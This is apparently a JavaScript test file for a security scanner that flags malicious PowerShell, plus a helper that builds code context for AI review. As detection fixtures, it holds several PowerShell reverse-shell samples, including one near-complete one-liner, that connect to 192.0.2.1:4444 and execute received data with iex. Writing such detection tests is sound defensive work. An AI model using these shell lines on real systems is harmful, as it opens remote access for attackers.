import assert from "node:assert/strict";
import { createRequire } from "node:module";
import test from "node:test";

const { buildCodeContext, runPatternChecks } = createRequire(import.meta.url)(
  "./security-scan.cjs",
);

const malicious = (content) =>
  runPatternChecks([{ path: "script.ps1", content }]).checks
    .noMaliciousPatterns;

test("port and TLS checks are not flagged as backdoors", () => {
  assert.equal(
    malicious(`$Client = New-Object System.Net.Sockets.TcpClient
$Async = $Client.BeginConnect($ComputerName, 443, $null, $null)
$Client.EndConnect($Async)
$Client.Close()`).passed,
    true,
  );
  assert.equal(
    malicious(`$tcp = New-Object Net.Sockets.TcpClient("example.com", 443)
$ssl = New-Object Net.Security.SslStream($tcp.GetStream())
$ssl.AuthenticateAsClient("example.com")`).passed,
    true,
  );
});

test("unrelated reads and script blocks elsewhere in the file are not flagged", () => {
  const gap = "\n# other code".repeat(70);
  assert.equal(
    malicious(`$Client = New-Object System.Net.Sockets.TcpClient
$Client.Close()${gap}
$Module = New-Module -ScriptBlock ([scriptblock]::Create($Code))
$Content = $Reader.ReadToEnd()`).passed,
    true,
  );
});

test("sockets that execute what they receive are flagged", () => {
  const shells = [
    "$client = New-Object System.Net.Sockets.TCPClient('192.0.2.1',4444)",
    "$c = New-Object Net.Sockets.TCPClient('192.0.2.1',4444)",
    "$c = [System.Net.Sockets.TcpClient]::new('192.0.2.1',4444)",
  ].map(
    (connect) => `${connect}
$i = $stream.Read($bytes, 0, $bytes.Length)
$out = iex $data`,
  );
  shells.push(
    "$client = New-Object System.Net.Sockets.TCPClient('192.0.2.1',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object System.Text.ASCIIEncoding).GetString($bytes,0,$i);$out = (iex $data 2>&1 | Out-String)}",
  );
  for (const shell of shells) {
    const check = malicious(shell);
    assert.equal(check.passed, false, shell);
    assert.match(check.reason, /Socket-based backdoor.*lines: 1/);
  }
});

test("AI context always contains code and respects the limit", () => {
  const files = [
    { path: "big.ps1", content: "a".repeat(50) },
    { path: "next.ps1", content: "b".repeat(50) },
  ];
  const oversized = buildCodeContext(files, 40);
  assert.ok(oversized.includes("big.ps1 (truncated)"));
  assert.ok(oversized.includes("a".repeat(40)));
  assert.ok(!oversized.includes("a".repeat(41)));
  assert.ok(!oversized.includes("next.ps1"));

  const partial = buildCodeContext(files, 60);
  assert.ok(partial.includes("a".repeat(50)));
  assert.ok(partial.includes("next.ps1 (truncated)"));
  assert.ok(partial.includes("b".repeat(10)));
  assert.ok(!partial.includes("b".repeat(11)));
});
